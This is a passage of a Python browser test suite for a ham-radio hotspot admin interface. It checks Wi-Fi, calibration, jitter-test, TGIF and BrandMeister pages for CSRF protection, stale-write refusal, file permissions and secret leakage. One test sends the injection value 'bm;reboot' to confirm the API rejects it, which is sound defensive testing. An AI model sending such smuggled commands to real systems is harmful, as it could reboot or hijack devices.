        status = {e["params"]["requestId"]: e["params"]["response"]["status"] for e in events if e["method"] == "Network.responseReceived"}
        return [status.get(e["params"]["requestId"]) for e in events if e["method"] == "Network.requestWillBeSent"
                and e["params"]["request"]["method"] == "POST" and e["params"]["request"]["url"] == origin + "/manage/api/wifi"]

    def no_secrets(stage, text):
        for s in secrets:
            if s in text:
                raise AssertionError(f"{stage}: a PSK or WPA hash reached the browser")

    history = stand.restarts()
    # 0. the page lists both networks; neither the GET nor the page carries a key
    go("wifi-conf", 2)
    equal("listed SSIDs", ssids(), ["QA-First", "QA-Second"])
    equal("PSK fields start blank", v.js("return [...document.querySelectorAll('.NetworkBoxes input[type=password]')].map(e => e.value)"), ["", ""])
    no_secrets("GET /manage/api/wifi", json.dumps(api("fetch('/manage/api/wifi').then(r=>r.text()).then(arguments[0])")))
    no_secrets("rendered page", v.js("return document.documentElement.outerHTML"))
    # 1. CSRF: a POST without the header is refused and writes nothing
    status, _ = post({"action": "save", "country": "GB", "networks": [{"id": "1", "ssid": "QA-Second", "psk": ""}]}, with_csrf=False)
    equal("save without CSRF", status, 403)
    equal("CSRF refusal keeps the file", on_disk(), fixture)
    # 2. Delete the first network and Save: one POST, only that block gone, root:root 0600
    go("wifi-conf", 2)
    v.events()
    v.click('input[aria-label="Delete network 0"]')
    wait("network box not removed", lambda: v.js("return document.querySelectorAll('.NetworkBoxes').length === 1"))
    v.click('form input[type=submit]')
    page_text("Wifi Settings Updated Successfully")
    page_text("Interface wlan0 is not present")
    equal("delete: POSTs", wifi_posts(), [200])
    deleted = header + second + trailer
    equal("delete: file", on_disk(), deleted)
    equal("delete: owner and mode", meta()[0], "root:root 600")
    go("wifi-conf", 1)
    equal("delete: fresh GET", ssids(), ["QA-Second"])
    # 3. Change the PSK of the remaining network: only its psk line changes, to the independent hash
    v.events()
    v.type_into('input[aria-label="PSK 0"]', new_second)
    v.click('form input[type=submit]')
    page_text("Wifi Settings Updated Successfully")
    equal("PSK change: POSTs", wifi_posts(), [200])
    changed = deleted.replace("\tpsk=" + second_hash + "\n", "\tpsk=" + wpa_psk("QA-Second", new_second) + "\n")
    assert changed != deleted
    equal("PSK change: file", on_disk(), changed)
    equal("PSK change: owner and mode", meta()[0], "root:root 600")
    if new_second in on_disk():
        raise AssertionError("the passphrase was written in plain text")
    # 4. Two tabs: tab A holds the form, tab B saves first; tab A's save is refused and installs nothing
    go("wifi-conf", 1)
    status, _ = post({"action": "save", "country": "DE", "networks": [{"id": "0", "ssid": "QA-Second", "psk": ""}]})
    equal("tab B save", status, 200)
    first_write = changed.replace("country=GB\n", "country=DE\n")
    equal("tab B: file", on_disk(), first_write)
    written = meta()
    v.events()
    v.js("const s=document.querySelector('select[aria-label=\"WiFi Country Code\"]'); s.value='FR'; s.dispatchEvent(new Event('change',{bubbles:true}))")
    v.click('form input[type=submit]')
    page_text("changed since this page was loaded")
    equal("tab A: POSTs", wifi_posts(), [409])
    equal("tab A: file is tab B's result", on_disk(), first_write)
    equal("tab A: no second install", meta(), written)
    go("wifi-conf", 1)
    equal("reload shows tab B's country", v.js("return document.querySelector('select[aria-label=\"WiFi Country Code\"]').value"), "DE")
    # 5. invalid input: the page blocks it, the API refuses it with the helper's reason
    v.click('input[value="Add Network"]')
    v.type_into('input[aria-label="SSID 1"]', "QA-Short")
    v.type_into('input[aria-label="PSK 1"]', "short")
    equal("invalid PSK disables Save", v.js("return document.querySelector('form input[type=submit]').disabled"), True)
    status, body = post({"action": "save", "country": "DE", "networks": [{"id": "0", "ssid": "QA-Second", "psk": ""}, {"ssid": "QA-Short", "psk": "short"}]})
    equal("invalid PSK status", (status, body.strip()), (422, "network 1: PSK must be 8-63 printable ASCII characters or exactly 64 hex characters"))
    status, _ = post({"action": "save", "country": "XX", "networks": []})
    equal("invalid country status", status, 422)
    equal("invalid input keeps the file", on_disk(), first_write)
    equal("invalid input: no install", meta(), written)
    # 6. the stand has no wlan0: status, Reset and Scan say so without touching anything
    go("wifi")
    page_text("Interface is not present")
    v.click('input[value="Reset WiFi Adapter"]')
    page_text("Interface wlan0 is not present")
    go("wifi-conf", 1)
    v.click('input[value="Scan for Networks (10 secs)"]')
    page_text("Interface wlan0 is not present")
    equal("adapter commands keep the file", meta(), written)
    equal("Wi-Fi restarts", stand.restarts(), history)
    same_pair("Wi-Fi leaves radio files", stand.pair(), original)
    print("PASS Chromium Wi-Fi (wpa_supplicant): two networks listed without keys; save without CSRF 403; Delete + Save "
          "sends one POST and removes only the first block (root:root 600), fresh GET shows one network; PSK change "
          "writes the independently computed WPA hash with every other byte kept; two-tab stale form 409 without a second "
          "install, reload shows the first write; invalid PSK blocked in the page and 422 from the API; missing wlan0 "
          "reported by status, Reset and Scan; no restarts, radio files unchanged", flush=True)


FAKES = Path(__file__).resolve().parent / "fixtures"


def stand_settings(stand):
    lines = stand.read("/etc/gospot/gospot.conf").decode().splitlines()
    return dict(line.split("=", 1) for line in lines if line and not line.startswith("#"))


def install_fake(stand, fake, path, text=None):
    """Put a test double where gospot.conf says the real tool lives."""
    body = fake.read_text() if text is None else text
    stand.exec("sh", "-c", 'mkdir -p "$(dirname "$1")" && printf "%s" "$2" >"$1" && chown root:root "$1" && chmod 755 "$1"',
               "sh", path, body)


def edit_ini(stand, path, sed):
    """sed -i on a radio INI, keeping the fixture's RADIO_PERM (sed -i writes a new file)."""
    owner, mode = RADIO_PERM.split()
    stand.exec("sh", "-c", 'sed -i "$2" "$1" && chown "$3" "$1" && chmod "$4" "$1"', "sh", path, sed, owner, mode)


def exercise_calibration(v, stand, origin, original):
    """Calibration (calibration.php) through Chromium: the real Go session and
    gospot-calibrate with a fake MMDVMCal at GOSPOT_BIN_DIR (no modem)."""
    conf = stand_settings(stand)
    ini = conf["CONF_MMDVMHOST"]
    unit = conf["UNIT_MMDVMHOST"]
    inputs = "/run/gospot-qa/mmdvmcal-input"
    install_fake(stand, FAKES / "fake-mmdvmcal", conf["GOSPOT_BIN_DIR"] + "/MMDVMCal")
    stand.exec("rm", "-f", inputs, inputs + ".args")
    edit_ini(stand, ini, "/^UARTSpeed=/a RXOffset=100")
    host, gw = stand.pair()
    equal("seeded RXOffset", host.splitlines().count(b"RXOffset=100"), 1)

    # gospot-calibrate first runs MMDVMCal for CALIBRATION_WARMUP seconds and
    # tells it to quit, as gospot-mmdvmcal does; that run's q comes first.
    warm = "q" if int(conf["CALIBRATION_WARMUP"]) else ""

    def keys():
        return stand.read(inputs).decode().removeprefix(warm) if stand.exists(inputs) else ""

    def text(selector):
        return v.js("return document.querySelector(arguments[0])?.textContent ?? null", selector)

    def led(name):
        return v.js("return document.querySelector(arguments[0])?.getAttribute('src') ?? ''", "#led" + name)

    def go(fragment):
        v.command("/url", {"url": origin + "/manage/#power"})
        v.command("/url", {"url": origin + "/manage/#" + fragment})
        wait(fragment + " did not load", lambda: v.js("const b=document.querySelector('#btnStart'); return !!b && !b.disabled"))

    def start_again():
        return v.command('/execute/async', {'script': """const done=arguments[arguments.length-1];
          fetch('/manage/api/calibration',{cache:'no-store'}).then(r=>r.json()).then(d=>fetch('/manage/api/calibration',
          {method:'POST',headers:{'Content-Type':'application/json','X-GoSpot-CSRF':d.csrf},body:JSON.stringify({action:'start'})}))
          .then(r=>done(r.status))""", 'args': []})

    go("calibration-debug")
    equal("Base Freq.", text("#lblBaseFreq"), "435000000 Hz")
    equal("Frequency", text("#lblFrequency"), "435000100 Hz")
    equal("Offset", text("#lblOffset"), "100")
    history = stand.restarts()
    # 1. Start: MMDVMHost held, MMDVMCal on the configured port, output on the page,
    #    then the page sets the saved frequency (RXFrequency + RXOffset) with e.
    v.click("#btnStart")
    wait("MMDVMCal output on the page", lambda: "Version: 1" in (text("#tail") or ""), timeout=20)
    equal("held for calibration", stand.restarts(), history + [unit + " stop"])
    equal("MMDVMCal runs", stand.read(inputs + ".args").decode().splitlines(), ["115200 /dev/ttyAMA0"] * (2 if warm else 1))
    wait("saved frequency sent", lambda: keys() == "e435000100\n", timeout=10)
    wait("frequency shown", lambda: text("#lblFrequency") == "435000100 Hz")
    time.sleep(1)  # the page ignores keys while the e request is still open (sendcmd_lock)
    # 2. buttons reach MMDVMCal's stdin
    v.click("#btnDStar")
    wait("D-Star key", lambda: keys() == "e435000100\nk")
    wait("D-Star LED", lambda: "20green" in led("DStar") and "20green" in led("Start"))
    v.click("#btnFreqP")
    wait("F key", lambda: keys() == "e435000100\nkF")
    wait("offset 150 shown", lambda: text("#lblOffset") == "150" and text("#lblFrequency") == "435000150 Hz")
    # 3. a second concurrent session is refused and changes nothing
    equal("second start", start_again(), 409)
    equal("second start restarts", stand.restarts(), history + [unit + " stop"])
    # 4. Save Offset writes exactly [Modem] RXOffset, keeps owner and mode, restarts nothing
    v.click("#btnSaveOffset")
    saved = host.replace(b"RXOffset=100\n", b"RXOffset=150\n")
    wait("RXOffset saved", lambda: stand.pair()[0] == saved)
    same_pair("Save Offset", stand.pair(), (saved, gw))
    stand.check_private("Save Offset", ini)
    equal("Save Offset restarts", stand.restarts(), history + [unit + " stop"])
    # 5. a stale page is refused and keeps the newer file
    edit_ini(stand, ini, "s/^RXOffset=150$/RXOffset=175/")
    newer = stand.pair()[0]
    v.click("#btnSaveOffset")
    wait("stale save not refused", lambda: v.js("return document.body.innerText.includes('changed since this page was loaded')"))
    same_pair("stale Save Offset", stand.pair(), (newer, gw))
    # 6. Stop: MMDVMCal quits, MMDVMHost is restarted once
    v.click("#btnStop")
    wait("MMDVMHost restored", lambda: stand.restarts() == history + [unit + " stop", unit + " ok"], timeout=20)
    equal("q reached MMDVMCal", keys(), "e435000100\nkFq")
    wait("Finnished on the page", lambda: "Finnished..." in (text("#tail") or "") and "20red" in led("Start"))
    wait("Start enabled again", lambda: v.js("return !document.querySelector('#btnStart').disabled"))
    history = stand.restarts()
    # 7. a page that goes away: the board stops the session and restores MMDVMHost
    v.click("#btnStart")
    wait("second session output", lambda: (text("#tail") or "").count("Version: 1") == 2, timeout=20)
    v.command("/url", {"url": origin + "/manage/#power"})
    idle = int(conf["CALIBRATION_IDLE_TIMEOUT"])
    wait("idle session restored", lambda: stand.restarts() == history + [unit + " stop", unit + " ok"], timeout=idle + 30)
    same_pair("calibration leaves the files", stand.pair(), (newer, gw))
    print("PASS Chromium Calibration: Start holds MMDVMHost and runs MMDVMCal on the [Modem] port, output and the saved "
          "frequency (e RXFrequency+RXOffset) shown; D-Star and + reach MMDVMCal's stdin; a second start 409; Save Offset "
          f"writes exactly [Modem] RXOffset ({RADIO_PERM}, no restart); stale page 409 keeps the newer file; Stop and an "
          "abandoned page both restart MMDVMHost once", flush=True)


def exercise_jitter(v, stand, origin, original):
    """Expert Jitter Test (jitter_test.php) through Chromium with a fake gospot-jittertest at GOSPOT_SBIN_DIR."""
    conf = stand_settings(stand)
    log = conf["GOSPOT_JITTER_LOG"]
    # The fake answers at once, then stays running for a few seconds.
    fake = (FAKES / "fake-jittertest").read_text().replace('sleep "${FAKE_JITTER_SLEEP:-0}"', "sleep 4")
    install_fake(stand, FAKES / "fake-jittertest", conf["GOSPOT_SBIN_DIR"] + "/gospot-jittertest", fake)
    stand.exec("sh", "-c", 'mkdir -p "$(dirname "$1")" && printf "old run\\n" >"$1"', "sh", log)
    history = stand.restarts()

    def tail():
        return v.js("return document.querySelector('#tail')?.textContent ?? ''")

    def running():
        return v.command('/execute/async', {'script': """const done=arguments[arguments.length-1];
          fetch('/manage/api/expert/jitter',{cache:'no-store'}).then(r=>r.json()).then(d=>done(d.running))""", 'args': []})

    def start_again(group):
        return v.command('/execute/async', {'script': """const [group,done]=arguments;
          fetch('/manage/api/expert/jitter',{cache:'no-store'}).then(r=>r.json()).then(d=>fetch('/manage/api/expert/jitter',
          {method:'POST',headers:{'Content-Type':'application/json','X-GoSpot-CSRF':d.csrf},body:JSON.stringify({group})}))
          .then(r=>done(r.status))""", 'args': [group]})

    expected = lambda group: "".join(f"{group}_Host_{n}\t\t\tAvg RTT: 2{n}.00ms\tPeak Deviation: 0.{n}0ms\n" for n in (1, 2, 3))
    # Let the authenticated admin page finish loading before the hash route
    # (an immediate navigation occasionally raced the Basic auth and got 401).
    v.command("/url", {"url": origin + "/manage/#power"})
    wait("admin page did not load", lambda: v.js("return !!document.querySelector('.container')"), timeout=15)
    v.command("/url", {"url": origin + "/manage/#expert-tool-jitter-brandmeister"})
    wait("BrandMeister results on the page", lambda: tail() == "Starting test, please wait...\n" + expected("BM"), timeout=15)
    equal("log replaced by the BM run", stand.read(log).decode(), expected("BM"))
    equal("log mode", stand.exec("stat", "-c", "%U:%G %a", log).stdout.decode().strip(), "root:root 644")
    # one run at a time
    equal("still running", running(), True)
    equal("second run", start_again("hblink"), 409)
    wait("run finished", lambda: running() is False, timeout=20)
    equal("unknown group", start_again("bm;reboot"), 400)
    # no group: DMR+, as jitter_test.php
    v.command("/url", {"url": origin + "/manage/#power"})
    v.command("/url", {"url": origin + "/manage/#expert-tool-jitter"})
    wait("DMR+ results on the page", lambda: tail() == "Starting test, please wait...\n" + expected("DMR+"), timeout=15)
    equal("log replaced by the DMR+ run", stand.read(log).decode(), expected("DMR+"))
    wait("second run finished", lambda: running() is False, timeout=20)
    equal("jitter restarts", stand.restarts(), history)
    same_pair("jitter leaves the radio files", stand.pair(), original)
    print("PASS Chromium Jitter Test: #expert-tool-jitter-brandmeister runs gospot-jittertest BM into a cleared log "
          "(root:root 644) and shows it; a second run 409 while one runs; unknown group 400; no group runs DMR+; no restarts",
          flush=True)


TGIF_ID = "234123401"
TGIF_LOG = "/run/gospot-qa/tgif-requests"
# Matches the TGIFSTG1 format of tgif_static_common.php; a stand-only value.
TGIF_TOKEN = "TGIFSTG1.00112233445566aa.bbccddeeff001122." + "QaStandOnlyToken_" + "x" * 30


def exercise_tgif(v, stand, origin, original):
    """TGIF connections table and both TGIF managers, against the fake TGIF API run by run.sh --tgif."""
    history = stand.restarts()
    seen = []

    def requests():
        data = stand.read(TGIF_LOG).decode() if stand.exists(TGIF_LOG) else ""
        return [json.loads(line) for line in data.splitlines()]

    def new_requests(before):
        return [{k: r[k] for k in ("scheme", "method", "path", "body", "auth")} for r in requests()[before:]]

    def network():
        # Every request and response body of the admin API seen by Chromium.
        for e in v.events():
            p = e["params"]
            if e["method"] == "Network.requestWillBeSent" and "/manage/api/" in p["request"]["url"]:
                seen.append(p["request"]["url"] + " " + p["request"].get("postData", ""))
            if e["method"] == "Network.responseReceived" and "/manage/api/links" in p["response"]["url"]:
                try:
                    seen.append(v.cdp("Network.getResponseBody", {"requestId": p["requestId"]})["body"])
                except Exception:  # a body the page dropped (204 or reload) carries nothing to leak
                    pass

    def no_token(stage):
        network()
        html = v.js("return document.documentElement.outerHTML")
        for name, text in (("page", html), ("network", "\n".join(seen))):
            if TGIF_TOKEN in text or "TGIFSTG1" in text:
                raise AssertionError(f"{stage}: TGIF token visible in {name} text")

    def cells():
        return v.js("const r = document.querySelector('#tgifStaticConnects table tr:nth-child(2)');"
                    "return r ? [...r.cells].map(c => c.innerText.trim()) : null")

    def submit(value):
        v.js("[...document.querySelectorAll('input[type=submit]')].find(b => b.value === arguments[0]).click()", value)

    def output(text):
        wait(f"command output {text!r}", lambda: v.js(
            "return [...document.querySelectorAll('td')].some(td => td.innerText.trim() === arguments[0])", text))

    def manager(tg, slot, action, button):
        v.type_into('input[name="tgifStaticTalkgroup"]', tg)
        v.js(f"document.getElementById('{slot}').click(); document.getElementById('{action}').click()")
        submit(button)

    def write_token(value):
        stand.exec("sh", "-c", 'umask 077; printf "[key]\\napikey=%s\\n" "$1" >"$2"; chown gospot-wizard:gospot-wizard "$2"',
                   "sh", value, "/etc/tgifapi.key")

    stand.exec("rm", "-f", TGIF_LOG)
    write_token(TGIF_TOKEN)
    v.events()
    # 1. the admin page paints at once: placeholder row first, TGIF data later (the fake API waits 1.5 s)
    v.command("/url", {"url": origin + "/manage/#power"})
    v.command("/url", {"url": origin + "/manage/"})
    wait("TGIF placeholder", lambda: cells() == ["tgif.network", TGIF_ID, "…", "…"])
    equal("TGIF Manager form with the placeholder",
          v.js("return ['Set Static','Set Dynamic'].every(x => [...document.querySelectorAll('input[type=submit]')].some(b => b.value === x))"), True)
    equal("legacy manager hidden", v.js("return !!document.querySelector('input[name=tgifNumber]')"), False)
    wait("TGIF table filled", lambda: cells() == ["tgif.network", TGIF_ID, "TG91(1)\nTG235(2)", "TG9990(2)"], timeout=10)
    got = new_requests(0)
    equal("initial TGIF requests", sorted((r["method"], r["path"], r["auth"]) for r in got),
          [("GET", f"/v1/dynamic-talkgroups/{TGIF_ID}", "token"), ("GET", f"/v1/static-talkgroups/{TGIF_ID}", "token")])
    no_token("table")
    # 2. add a static TG on TS1: exactly one POST with the classic body, then the table is reloaded
    before = len(requests())
    manager("31665", "rbTgifTS1", "rbTgifAdd", "Set Static")
    output("Static Talkgroup added.")
    equal("add static request", new_requests(before)[:1],
          [{"scheme": "https", "method": "POST", "path": f"/v1/static-talkgroups/{TGIF_ID}",
            "body": '{"slot":1,"talkgroup":31665}', "auth": "token"}])
    wait("table shows the added TG", lambda: (cells() or [""] * 3)[2] == "TG91(1)\nTG235(2)\nTG31665(1)", timeout=12)
    # 3. remove a static TG on TS2: exactly one DELETE
    before = len(requests())
    manager("235", "rbTgifTS2", "rbTgifDel", "Set Static")
    output("Static Talkgroup removed.")
    equal("remove static request", new_requests(before)[:1],
          [{"scheme": "https", "method": "DELETE", "path": f"/v1/static-talkgroups/{TGIF_ID}",
            "body": '{"slot":2,"talkgroup":235}', "auth": "token"}])
    wait("table without the removed TG", lambda: (cells() or [""] * 3)[2] == "TG91(1)\nTG31665(1)", timeout=12)
    # 4. Set Dynamic / Remove unlinks with TG 4000
    before = len(requests())
    manager("91", "rbTgifTS2", "rbTgifDel", "Set Dynamic")
    output("Dynamic Talkgroup unlinked.")
    equal("dynamic unlink request", new_requests(before)[:1],
          [{"scheme": "https", "method": "POST", "path": f"/v1/dynamic-talkgroups/{TGIF_ID}",
            "body": '{"slot":2,"talkgroup":4000}', "auth": "token"}])
    wait("dynamic cell after unlink", lambda: (cells() or [""] * 4)[3] == "None", timeout=12)
    # 5. an invalid talkgroup is refused by the board and never reaches TGIF
    before = len(requests())
    manager("0", "rbTgifTS1", "rbTgifAdd", "Set Static")
    output("Enter a valid talkgroup and timeslot.")
    equal("invalid TG sent nothing", new_requests(before), [])
    wait("form back after the refusal", lambda: v.js("return !!document.querySelector('input[name=tgifStaticTalkgroup]')"))
    no_token("static manager")
    # 6. no token: the legacy link manager replaces both, and sends no Authorization
    write_token("None")
    v.command("/url", {"url": origin + "/manage/#power"})
    v.command("/url", {"url": origin + "/manage/"})
    wait("legacy TGIF manager", lambda: v.js("return !!document.querySelector('input[name=tgifNumber]')"))
    equal("static table hidden", v.js("return !!document.getElementById('tgifStaticConnects')"), False)
    equal("static manager hidden", v.js("return !!document.querySelector('input[name=tgifStaticTalkgroup]')"), False)
    before = len(requests())
    v.type_into('input[name="tgifNumber"]', "91")
    v.js("document.querySelector('input[name=tgifSlot][value=\"1\"]').click();"
         "document.querySelector('input[name=tgifAction][value=LINK]').click()")
    submit("Modify Static")
    output("TGIF API: OK")
    # The stand hotspot is simplex (Slot1=0), so tgif_manager.php always targets TS2 (slot index 1).
    equal("legacy request", new_requests(before),
          [{"scheme": "http", "method": "GET", "path": f"/api/sessions/update/{TGIF_ID}/1/91", "body": "", "auth": ""}])
    no_token("legacy manager")
    wizard_log = stand.read("/tmp/gospot-wizard.log").decode(errors="replace")
    if TGIF_TOKEN in wizard_log:
        raise AssertionError("TGIF token in the wizard log")
    same_pair("TGIF leaves radio files", stand.pair(), original)
    equal("TGIF restarts", stand.restarts(), history)
    print("PASS Chromium TGIF: admin page paints the classic table with placeholders, then the fake API's static "
          "TG91(1) TG235(2) and dynamic TG9990(2); Set Static add/remove and Set Dynamic remove send exactly one "
          "POST/DELETE/POST with the classic JSON and Bearer token, the table reloads; TG 0 refused without a request; "
          "without a token the legacy manager sends one GET sessions/update/<id>/1/91 (simplex TS2) without "
          "Authorization; token absent from page, network bodies and wizard log; radio files and services untouched", flush=True)


BM_LOG = "/run/gospot-qa/bm-requests"
BM_EXPECT = "/run/gospot-qa/bm-expected-key"
BM_FAIL = "/run/gospot-qa/bm-fail"
BM_PEER = 234123401
# BrandMeister API v2 keys are long JWTs; stand-only values in that format.
BM_KEY = "eyJhbGciOiJIUzI1NiJ9." + "QaStandOnlyBMKey_" + "x" * 220 + ".c2lnbmF0dXJl"
BM_WRONG = "eyJhbGciOiJIUzI1NiJ9." + "QaStandWrongBMKey_" + "y" * 220 + ".c2lnbmF0dXJl"
BM_HOSTS = ("DMRGateway\t0000\t127.0.0.1\tnone\t62031\n"
            "BM_2341_United_Kingdom\t2341\t192.0.2.41\tpassw0rd\t62031\n"
            "BM_2621_Germany\t2621\t192.0.2.62\tpassw0rd\t62031\n"
            "BM_2551_Ukraine\t2551\t192.0.2.55\tpassw0rd\t62031\n"
            "TGIF_Network\t0000\ttgif.network\tpassw0rd\t62031\n")
BM_TGS = "91;0;World-wide\n235;0;UK Wide\n2341;0;UK Call\n9990;0;Parrot\n25501;0;Ukraine Kyiv\n"


def exercise_bm(v, stand, origin, original):
    """BrandMeister page (#brandmeister) against fake_bm.py run by run.sh --bm (BM-01 acceptance)."""
    host, gw = original
    history = stand.restarts()
    hosts = stand_settings(stand)["GOSPOT_HOSTS_DIR"]
    marker = "/etc/dstar-radio.mmdvmhost"
    seen = []
    stand.exec("sh", "-c", 'umask 077; mkdir -p "$1"; printf "%s" "$2" >"$1/DMR_Hosts.txt"; printf "%s" "$3" >"$1/TGList_BM.txt";'
               ' chmod 644 "$1/DMR_Hosts.txt" "$1/TGList_BM.txt"; printf "[Modem]\\nHardware=zumspotgpio\\n" >"$4"; chmod 644 "$4";'
               ' printf "%s" "$5" >"$6"; rm -f "$7" "$8" /etc/bmapi.key',
               "sh", hosts, BM_HOSTS, BM_TGS, marker, BM_KEY, BM_EXPECT, BM_LOG, BM_FAIL)

    def requests():
        data = stand.read(BM_LOG).decode() if stand.exists(BM_LOG) else ""
        return [json.loads(line) for line in data.splitlines()]

    def since(before):
        return [(r["method"], r["path"], r["body"], r["auth"]) for r in requests()[before:]]

    profile = ("GET", f"/v2/device/{BM_PEER}/profile", "", "")

    def network():
        """Admin API requests and responses Chromium saw since the last call."""
        posts = []
        for e in v.events():
            p = e["params"]
            if e["method"] == "Network.requestWillBeSent" and "/manage/api/" in p["request"]["url"]:
                req = p["request"]
                seen.append(req["url"] + " " + json.dumps(req.get("headers", {})) + " " + req.get("postData", ""))
                if req["method"] == "POST":
                    posts.append(req)
            if e["method"] == "Network.responseReceived" and "/manage/api/" in p["response"]["url"]:
                try:
                    seen.append(v.cdp("Network.getResponseBody", {"requestId": p["requestId"]})["body"])
                except Exception:  # a body the page dropped (204 or reload) carries nothing to leak
                    pass
        return posts

    def text(testid):
        return v.js(f"return document.querySelector('[data-testid={testid}]')?.innerText.trim() ?? null")

    def statics():
        return v.js("return [...document.querySelectorAll('[data-testid=bm-static-row]')].map(r => [...r.cells].slice(0, 3).map(c => c.innerText.trim()))")

    def notice(role):
        return v.js(f"return document.querySelector('[role={role}]')?.innerText.trim() ?? ''")

    def idle():
        # Commands re-read the peer and the profile; buttons are enabled again afterwards.
        wait("page idle", lambda: v.js("const b = document.querySelector('input[value=\"Add Static\"]');"
                                       "return !!b && !b.disabled && !document.body.innerText.includes('Loading')"), timeout=15)

    def open_page(via_menu=False):
        if via_menu:
            v.command("/url", {"url": origin + "/manage/#power"})
            v.command("/url", {"url": origin + "/manage/"})
            wait("admin menu BrandMeister link", lambda: v.js("return !!document.querySelector('.header a[href=\"/manage/#brandmeister\"]')"))
            v.js("document.querySelector('.header a[href=\"/manage/#brandmeister\"]').click()")
        else:
            v.command("/url", {"url": origin + "/manage/#power"})
            v.command("/url", {"url": origin + "/manage/#brandmeister"})
        wait("BrandMeister page", lambda: text("bm-peer-id") == str(BM_PEER), timeout=15)
        idle()

    def type_tg(query, want):
        v.type_into('input[aria-label="Find TG or name"]', query)
        wait(f"TG search {query!r}", lambda: v.js("return document.querySelector('select[aria-label=Talkgroup]').value") == str(want))

    def check_post(stage, posts, path, body):
        equal(stage + " browser POSTs", [(p["url"].split("/manage/api/")[1], json.loads(p["postData"])) for p in posts], [(path, body)])
        token = next((v for k, v in posts[0]["headers"].items() if k.lower() == "x-gospot-csrf"), "")
        if not re.fullmatch(r"[0-9a-f]{64}", token):
            raise AssertionError(f"{stage}: CSRF header {token!r}")

    def no_secret(stage):
        network()
        html = v.js("return document.documentElement.outerHTML + [...document.querySelectorAll('input')].map(i => i.value).join(' ')")
        logs = stand.read("/tmp/gospot-wizard.log").decode(errors="replace") + stand.read(BM_LOG).decode()
        for name, body in (("page", html), ("network", "\n".join(seen)), ("logs", logs)):
            for secret in (BM_KEY, BM_WRONG, "QaStand"):
                if secret in body:
                    raise AssertionError(f"{stage}: BrandMeister key visible in {name} text")

    v.events()
    # 1. the admin menu opens the page; the peer, its mode and master; the public profile without a key
    open_page(via_menu=True)
    equal("peer mode", text("bm-peer-mode"), "Simplex (slot 0)")
    equal("peer master", text("bm-peer-master"), "BM 2341 United Kingdom")
    equal("key state", text("bm-key-state"), "not set")
    equal("static subscriptions", statics(), [["0", "91", "World-wide"]])
    equal("dynamic subscriptions", v.js("return [...document.querySelectorAll('[data-testid=bm-dynamic-row]')].map(r => r.innerText.trim())"),
          ["0\t9990\tParrot"])
    equal("slot options", v.js("return [...document.querySelectorAll('select[aria-label=Slot] option')].map(o => o.value)"), ["0"])
    # The admin page on the way shows the BrandMeister links too (it reads
    # DMRGateway through RADIO_CONFIG_GROUP, SEC-01): only public profile reads.
    initial = since(0)
    equal("initial API requests", (bool(initial), set(initial)), (True, {profile}))
    network()
    # 2. no key: Add is refused by the board with the reason, nothing reaches BrandMeister
    before = len(requests())
    type_tg("uk call", 2341)
    v.click('input[value="Add Static"]')
    wait("no-key refusal", lambda: "Save a BrandMeister API key first." in notice("alert"))
    idle()
    equal("no key: no success message", notice("status"), "")
    equal("no key: API requests", since(before), [profile])
    check_post("no key", network(), "bm/subscription", {"peer": BM_PEER, "slot": 0, "group": 2341, "action": "add"})
    equal("no key: subscriptions", statics(), [["0", "91", "World-wide"]])
    # 3. a wrong key is stored (0600, never shown) and BrandMeister's refusal is reported
    v.type_into('input[aria-label="BrandMeister API key"]', BM_WRONG)
    v.click('input[value="Save Key"]')
    wait("key saved", lambda: notice("status") == "BrandMeister API key saved.")
    idle()
    check_post("key", network(), "bm/key", {"key": BM_WRONG})
    equal("key file", stand.read("/etc/bmapi.key").decode(), "[key]\napikey=" + BM_WRONG + "\n\n")
    equal("key file owner and mode", stand.exec("stat", "-c", "%U %a", "/etc/bmapi.key").stdout.decode().strip(), "gospot-wizard 600")
    equal("key state after save", text("bm-key-state"), "set")
    equal("key field cleared", v.js("return document.querySelector('input[aria-label=\"BrandMeister API key\"]').value"), "")
    seen.clear()  # the key form's own request body carried the key; from here on nothing may
    before = len(requests())
    type_tg("2341", 2341)
    v.click('input[value="Add Static"]')
    wait("wrong-key refusal", lambda: "refused the API key (HTTP 401)" in notice("alert"))
    idle()
    equal("wrong key: no success message", notice("status"), "")
    equal("wrong key: API requests", since(before),
          [("POST", f"/v2/device/{BM_PEER}/talkgroup/", '{"group":"2341","slot":"0"}', "other"), profile])
    check_post("wrong key", network(), "bm/subscription", {"peer": BM_PEER, "slot": 0, "group": 2341, "action": "add"})
    equal("wrong key: subscriptions", statics(), [["0", "91", "World-wide"]])
    # 4. the right key, BrandMeister answering 503: the reason is shown, nothing changes
    v.type_into('input[aria-label="BrandMeister API key"]', BM_KEY)
    v.click('input[value="Save Key"]')
    wait("right key saved", lambda: notice("status") == "BrandMeister API key saved.")
    idle()
    network()
    seen.clear()
    equal("right key file", stand.read("/etc/bmapi.key").decode(), "[key]\napikey=" + BM_KEY + "\n\n")
    stand.exec("sh", "-c", 'echo 503 >"$1"', "sh", BM_FAIL)
    before = len(requests())
    v.click('input[value="Add Static"]')
    wait("503 refusal", lambda: "BrandMeister API: HTTP 503." in notice("alert"))
    idle()
    equal("503: no success message", notice("status"), "")
    equal("503: API requests", since(before), [("POST", f"/v2/device/{BM_PEER}/talkgroup/", '{"group":"2341","slot":"0"}', "key"), profile])
    network()
    equal("503: subscriptions", statics(), [["0", "91", "World-wide"]])
    stand.exec("rm", "-f", BM_FAIL)
    # 5. add the TG picked from the list: one authorized POST, then the profile is read again
    before = len(requests())
    type_tg("uk call", 2341)
    v.click('input[value="Add Static"]')
    wait("add reported", lambda: notice("status") == "Talkgroup 2341 added on slot 0.")
    idle()
    equal("add: API requests", since(before), [("POST", f"/v2/device/{BM_PEER}/talkgroup/", '{"group":"2341","slot":"0"}', "key"), profile])
    check_post("add", network(), "bm/subscription", {"peer": BM_PEER, "slot": 0, "group": 2341, "action": "add"})
    equal("add: subscriptions", statics(), [["0", "91", "World-wide"], ["0", "2341", "UK Call"]])
    before = len(requests())
    v.command("/refresh", {})
    wait("reloaded page", lambda: text("bm-peer-id") == str(BM_PEER), timeout=15)
    idle()
    equal("reload after add repeats nothing", since(before), [profile])
    equal("reload after add: browser POSTs", network(), [])
    equal("reload after add: subscriptions", statics(), [["0", "91", "World-wide"], ["0", "2341", "UK Call"]])
    # 6. remove the same subscription: one authorized DELETE, the other group stays
    before = len(requests())
    v.click('input[aria-label="Remove 2341 from slot 0"]')
    wait("remove reported", lambda: notice("status") == "Talkgroup 2341 removed from slot 0.")
    idle()
    equal("remove: API requests", since(before), [("DELETE", f"/v2/device/{BM_PEER}/talkgroup/0/2341", "", "key"), profile])
